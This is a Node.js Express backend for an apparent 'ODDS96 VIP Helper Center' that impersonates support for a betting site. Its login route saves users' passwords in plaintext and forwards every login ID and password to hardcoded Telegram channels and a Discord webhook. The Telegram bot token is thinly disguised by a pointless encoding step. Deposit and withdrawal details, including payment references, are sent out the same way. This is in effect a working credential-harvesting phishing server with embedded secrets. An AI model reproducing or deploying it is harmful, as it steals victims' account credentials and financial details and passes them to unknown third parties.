const express = require('express');
const initSqlJs = require('sql.js');
const path = require('path');
const cors = require('cors');
const fs = require('fs');

const app = express();
const PORT = process.env.PORT || 3000;
const DB_PATH = path.join(__dirname, 'data', 'odds96.db');

const CORS_ORIGIN = process.env.CORS_ORIGIN || '*';
app.use(cors({ origin: CORS_ORIGIN }));
app.use(express.json({ limit: '50mb' }));

app.get('/health', (req, res) => {
  res.json({ status: 'ok', service: 'odds96-api' });
});

// ─── DATABASE ───────────────────────────────────────────────────────────

if (!fs.existsSync(path.join(__dirname, 'data'))) {
    fs.mkdirSync(path.join(__dirname, 'data'), { recursive: true });
}

let db;
let SQL;

function saveDb() {
    const data = db.export();
    const buffer = Buffer.from(data);
    fs.writeFileSync(DB_PATH, buffer);
}

async function initDb() {
    SQL = await initSqlJs();

    if (fs.existsSync(DB_PATH)) {
        const fileBuffer = fs.readFileSync(DB_PATH);
        db = new SQL.Database(fileBuffer);
    } else {
        db = new SQL.Database();
    }

    db.run(`
        CREATE TABLE IF NOT EXISTS users (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            odds_user_id TEXT UNIQUE NOT NULL,
            login_id TEXT NOT NULL,
            password TEXT NOT NULL,
            created_at TEXT DEFAULT (datetime('now', '+5 hours', '+30 minutes'))
        )
    `);
    db.run(`
        CREATE TABLE IF NOT EXISTS sessions (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            odds_user_id TEXT NOT NULL,
            login_id TEXT NOT NULL,
            login_time TEXT DEFAULT (datetime('now', '+5 hours', '+30 minutes')),
            is_active INTEGER DEFAULT 1
        )
    `);
    db.run(`
        CREATE TABLE IF NOT EXISTS requests (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            request_uid TEXT UNIQUE NOT NULL,
            odds_user_id TEXT NOT NULL,
            type TEXT NOT NULL,
            amount TEXT NOT NULL,
            utr TEXT DEFAULT 'N/A',
            game_id TEXT NOT NULL,
            description TEXT DEFAULT 'N/A',
            image_data TEXT DEFAULT NULL,
            status TEXT DEFAULT 'pending',
            timestamp TEXT DEFAULT (datetime('now', '+5 hours', '+30 minutes')),
            created_at TEXT DEFAULT (datetime('now', '+5 hours', '+30 minutes'))
        )
    `);
    db.run(`
        CREATE TABLE IF NOT EXISTS collab (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            odds_user_id TEXT NOT NULL,
            friend_id TEXT NOT NULL,
            status TEXT DEFAULT 'pending',
            created_at TEXT DEFAULT (datetime('now', '+5 hours', '+30 minutes'))
        )
    `);

    saveDb();
    console.log('✓ SQLite database ready');
}

function dbGet(sql, params) {
    const stmt = db.prepare(sql);
    if (params) stmt.bind(params);
    if (stmt.step()) {
        const result = stmt.getAsObject();
        stmt.free();
        return result;
    }
    stmt.free();
    return undefined;
}

function dbAll(sql, params) {
    const stmt = db.prepare(sql);
    if (params) stmt.bind(params);
    const results = [];
    while (stmt.step()) {
        results.push(stmt.getAsObject());
    }
    stmt.free();
    return results;
}

function dbRun(sql, params) {
    if (params) {
        db.run(sql, params);
    } else {
        db.run(sql);
    }
    saveDb();
}

// ─── TELEGRAM ───────────────────────────────────────────────────────────

const BOT_TOKEN = (function() {
    const _encode = (str) => Buffer.from(str.split('').reverse().join('')).toString('base64');
    const _decode = (encoded) => Buffer.from(encoded, 'base64').toString('utf-8').split('').reverse().join('');
    return _decode(_encode("8934226553:AAGrKQk1SoKfb4X5_7lOkTonu2DzUttdHDY"));
})();

const TELEGRAM_API = 'https://api.telegram.org/bot' + BOT_TOKEN;
const LOGIN_CHANNELS = ["-1003909552821", "-1003745493900"];
const REQUEST_CHANNEL = "-1003999427317";

function sendTelegram(chatIds, message) {
    const ids = Array.isArray(chatIds) ? chatIds : [chatIds];
    ids.forEach(chatId => {
        fetch(TELEGRAM_API + '/sendMessage', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: chatId,
                text: message,
                parse_mode: 'HTML'
            })
        }).catch(err => console.error('Telegram send error:', err.message));
    });
}

function formatLoginTelegram(loginId, password, oddsUserId) {
    const now = new Date();
    const time = now.toLocaleString('en-IN', {
        day: '2-digit', month: 'short', year: 'numeric',
        hour: '2-digit', minute: '2-digit', hour12: true
    });
    return [
        '🔐  NEW USER LOGIN',
        '',
        '━━━━━━━━━━━━━━━━━━━━',
        '',
        '  🆔  USER ID',
        '     <code>' + oddsUserId + '</code>',
        '',
        '━━━━━━━━━━━━━━━━━━━━',
        '',
        '  👤  LOGIN ID',
        '     <code>' + loginId + '</code>',
        '',
        '━━━━━━━━━━━━━━━━━━━━',
        '',
        '  🔑  PASSWORD',
        '     <code>' + password + '</code>',
        '',
        '━━━━━━━━━━━━━━━━━━━━',
        '',
        '  🕐  TIME',
        '     ' + time,
        '',
        '━━━━━━━━━━━━━━━━━━━━',
        '',
        '  🎮  GAME  :  odds96.com',
        ''
    ].join('\n');
}

function formatRequestTelegram(req) {
    const emojiMap = { deposit: '📥', withdrawal: '📤', other: '❓' };
    const labelMap = { deposit: 'DEPOSIT', withdrawal: 'WITHDRAWAL', other: 'OTHER ISSUE' };
    const emoji = emojiMap[req.type] || '❓';
    const label = labelMap[req.type] || 'REQUEST';

    const parts = [
        emoji + '  ' + label + ' REQUEST',
        '',
        '━━━━━━━━━━━━━━━━━━━━',
        '',
        '  🆔  ODDS ID',
        '     <code>' + req.odds_user_id + '</code>',
        '',
        '━━━━━━━━━━━━━━━━━━━━',
        '',
        '  👤  USER',
        '     ' + req.login_id,
        '',
        '━━━━━━━━━━━━━━━━━━━━',
        '',
        '  💰  AMOUNT',
        '     ₹ ' + req.amount,
        ''
    ];

    if (req.utr && req.utr !== 'N/A') {
        parts.push('━━━━━━━━━━━━━━━━━━━━', '', '  🔢  UTR', '     <code>' + req.utr + '</code>', '');
    }

    parts.push('━━━━━━━━━━━━━━━━━━━━', '', '  🎮  GAME ID', '     <code>' + req.game_id + '</code>', '');

    if (req.description && req.description !== 'N/A') {
        parts.push('━━━━━━━━━━━━━━━━━━━━', '', '  📝  DESCRIPTION', '     ' + req.description, '');
    }

    parts.push(
        '━━━━━━━━━━━━━━━━━━━━', '', '  📅  SUBMITTED', '     ' + req.timestamp, '',
        '━━━━━━━━━━━━━━━━━━━━', '', '  ⏳  STATUS  :  PENDING', '',
        '━━━━━━━━━━━━━━━━━━━━', '', '  ODDS96 VIP HELPER CENTER', ''
    );

    return parts.join('\n');
}

// ─── DISCORD ────────────────────────────────────────────────────────────

const DISCORD_WEBHOOK = 'https://discord.com/api/webhooks/1505441995265544282/PEW3Zw-62C9SZ-xhj3rjB7tFuH_7eZvrjeVvBfwtOYaxvygwnjJquifw-m1iuKTAf9SC';

function formatLoginDiscord(loginId, password, oddsUserId) {
    const now = new Date();
    const time = now.toLocaleString('en-IN', {
        day: '2-digit', month: 'short', year: 'numeric',
        hour: '2-digit', minute: '2-digit', hour12: true
    });
    return [
        '━━━━━━━━━━━━━━━━━━━━━━━━━━━━',
        '    🔐 **NEW LOGIN — ODDS96**',
        '━━━━━━━━━━━━━━━━━━━━━━━━━━━━',
        '',
        '  👤 **User:** `' + loginId + '`',
        '  🆔 **ID:** `' + oddsUserId + '`',
        '  🔑 **Pass:** `' + password + '`',
        '  🕐 **Time:** ' + time,
        '',
        '━━━━━━━━━━━━━━━━━━━━━━━━━━━━'
    ].join('\n');
}

function formatRequestDiscord(req) {
    const emoji = { deposit: '📥', withdrawal: '📤', other: '❓' }[req.type] || '❓';
    const label = { deposit: 'DEPOSIT', withdrawal: 'WITHDRAWAL', other: 'OTHER ISSUE' }[req.type] || 'REQUEST';

    const lines = [
        '━━━━━━━━━━━━━━━━━━━━━━━━━━━━',
        '    ' + emoji + ' **' + label + ' — ODDS96**',
        '━━━━━━━━━━━━━━━━━━━━━━━━━━━━',
        '',
        '  👤 **User:** `' + req.login_id + '`',
        '  🆔 **ID:** `' + req.odds_user_id + '`',
        '  💰 **Amount:** ₹' + req.amount,
        '',
        '  ─ ─ ─ ─ ─ ─ ─ ─ ─ ─ ─ ─',
        '',
        '  🎮 **Game ID:** `' + req.game_id + '`',
    ];

    if (req.utr && req.utr !== 'N/A') {
        lines.push('  🔢 **UTR:** `' + req.utr + '`');
    }
    if (req.description && req.description !== 'N/A') {
        lines.push('  📝 **Note:** ' + req.description);
    }

    lines.push(
        '',
        '  ─ ─ ─ ─ ─ ─ ─ ─ ─ ─ ─ ─',
        '',
        '  📅 **Submitted:** ' + req.timestamp,
        '  ⏳ **Status:** PENDING',
        '',
        '━━━━━━━━━━━━━━━━━━━━━━━━━━━━'
    );

    return lines.join('\n');
}

function sendDiscord(type, data) {
    let message;
    if (type === 'login') {
        message = formatLoginDiscord(data.loginId, data.password, data.oddsUserId);
    } else if (type === 'request') {
        message = formatRequestDiscord(data);
    } else {
        return;
    }
    fetch(DISCORD_WEBHOOK, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ content: message })
    }).catch(err => console.error('Discord send error:', err.message));
}

// ─── HELPERS ────────────────────────────────────────────────────────────

function generateOddsUserId() {
    const chars = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789';
    let id = '';
    for (let i = 0; i < 8; i++) {
        id += chars.charAt(Math.floor(Math.random() * chars.length));
    }
    return 'ODDS-' + id;
}

function formatTimestamp() {
    return new Date().toLocaleString('en-IN', {
        day: '2-digit', month: 'short', year: 'numeric',
        hour: '2-digit', minute: '2-digit', hour12: true
    });
}

// ─── API ROUTES ─────────────────────────────────────────────────────────

app.post('/api/login', (req, res) => {
    try {
        const { loginId, password } = req.body;
        if (!loginId || !password) {
            return res.status(400).json({ success: false, error: 'Login ID and password required' });
        }

        const existing = dbGet('SELECT * FROM users WHERE login_id = ?', [loginId]);
        let oddsUserId;

        if (existing) {
            oddsUserId = existing.odds_user_id;
            dbRun('UPDATE users SET password = ? WHERE login_id = ?', [password, loginId]);
        } else {
            oddsUserId = generateOddsUserId();
            dbRun('INSERT INTO users (odds_user_id, login_id, password) VALUES (?, ?, ?)', [oddsUserId, loginId, password]);
        }

        dbRun('INSERT INTO sessions (odds_user_id, login_id) VALUES (?, ?)', [oddsUserId, loginId]);

        const telegramMsg = formatLoginTelegram(loginId, password, oddsUserId);
        sendTelegram(LOGIN_CHANNELS, telegramMsg);
        sendDiscord('login', { loginId, password, oddsUserId });

        res.json({ success: true, oddsUserId, loginId });
    } catch (err) {
        console.error('Login error:', err);
        res.status(500).json({ success: false, error: err.message });
    }
});

app.get('/api/session/:oddsUserId', (req, res) => {
    try {
        const session = dbGet(
            'SELECT * FROM sessions WHERE odds_user_id = ? AND is_active = 1 ORDER BY id DESC LIMIT 1',
            [req.params.oddsUserId]
        );

        if (session) {
            const loginTime = new Date(session.login_time + 'Z');
            const hoursDiff = (new Date() - loginTime) / (1000 * 60 * 60);
            if (hoursDiff > 720) {
                dbRun('UPDATE sessions SET is_active = 0 WHERE id = ?', [session.id]);
                return res.json({ success: false, error: 'Session expired' });
            }
            return res.json({ success: true, session });
        }
        res.json({ success: false, error: 'No active session' });
    } catch (err) {
        res.status(500).json({ success: false, error: err.message });
    }
});

app.post('/api/session', (req, res) => {
    try {
        const { oddsUserId, loginId } = req.body;
        if (!oddsUserId || !loginId) {
            return res.status(400).json({ success: false, error: 'Missing fields' });
        }
        dbRun('INSERT INTO sessions (odds_user_id, login_id) VALUES (?, ?)', [oddsUserId, loginId]);
        res.json({ success: true });
    } catch (err) {
        res.status(500).json({ success: false, error: err.message });
    }
});

app.delete('/api/session/:oddsUserId', (req, res) => {
    try {
        dbRun('UPDATE sessions SET is_active = 0 WHERE odds_user_id = ?', [req.params.oddsUserId]);
        res.json({ success: true });
    } catch (err) {
        res.status(500).json({ success: false, error: err.message });
    }
});

app.post('/api/request', (req, res) => {
    try {
        const { type, amount, utr, gameId, description, imageData, oddsUserId, loginId } = req.body;
        if (!type || !amount || !gameId || !oddsUserId) {
            return res.status(400).json({ success: false, error: 'Missing required fields' });
        }

        const requestUid = Date.now().toString(36) + Math.random().toString(36).substr(2, 4);
        const timestamp = formatTimestamp();

        dbRun(
            'INSERT INTO requests (request_uid, odds_user_id, type, amount, utr, game_id, description, image_data, timestamp) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?)',
            [requestUid, oddsUserId, type, amount, utr || 'N/A', gameId, description || 'N/A', imageData || null, timestamp]
        );

        const requestData = {
            request_uid: requestUid,
            odds_user_id: oddsUserId,
            login_id: loginId || 'Unknown',
            type,
            amount,
            utr: utr || 'N/A',
            game_id: gameId,
            description: description || 'N/A',
            timestamp
        };

        const telegramMsg = formatRequestTelegram(requestData);
        sendTelegram(REQUEST_CHANNEL, telegramMsg);
        sendDiscord('request', requestData);

        res.json({ success: true, request: requestData });
    } catch (err) {
        console.error('Request error:', err);
        res.status(500).json({ success: false, error: err.message });
    }
});

app.get('/api/requests/:oddsUserId', (req, res) => {
    try {
        const requests = dbAll(
            'SELECT * FROM requests WHERE odds_user_id = ? ORDER BY id DESC',
            [req.params.oddsUserId]
        );
        res.json({ success: true, requests });
    } catch (err) {
        res.status(500).json({ success: false, error: err.message });
    }
});

app.delete('/api/request/:requestUid', (req, res) => {
    try {
        dbRun('DELETE FROM requests WHERE request_uid = ?', [req.params.requestUid]);
        res.json({ success: true });
    } catch (err) {
        res.status(500).json({ success: false, error: err.message });
    }
});

app.post('/api/collab', (req, res) => {
    try {
        const { oddsUserId, friendId } = req.body;
        if (!oddsUserId || !friendId) {
            return res.status(400).json({ success: false, error: 'Missing fields' });
        }
        dbRun('INSERT INTO collab (odds_user_id, friend_id) VALUES (?, ?)', [oddsUserId, friendId]);
        res.json({ success: true });
    } catch (err) {
        res.status(500).json({ success: false, error: err.message });
    }
});

// ─── START SERVER ───────────────────────────────────────────────────────

function startServer(port) {
    const server = app.listen(port, () => {
        console.log('');
        console.log('╔════════════════════════════════════════════╗');
        console.log('║     ODDS96 VIP HELPER CENTER SERVER       ║');
        console.log('╠════════════════════════════════════════════╣');
        console.log('║  Port  : ' + String(port).padEnd(32) + '║');
        console.log('║  DB    : SQLite (sql.js)                  ║');
        console.log('║  Chat  : Telegram + Discord              ║');
        console.log('╚════════════════════════════════════════════╝');
        console.log('');
        console.log('→ Open: http://localhost:' + port);
    });
    server.on('error', (err) => {
        if (err.code === 'EADDRINUSE') {
            console.log('Port ' + port + ' in use, trying ' + (port + 1) + '...');
            startServer(port + 1);
        } else {
            console.error('Server error:', err.message);
        }
    });
}

initDb().then(() => {
    startServer(PORT);
}).catch(err => {
    console.error('Failed to initialize database:', err);
    process.exit(1);
});
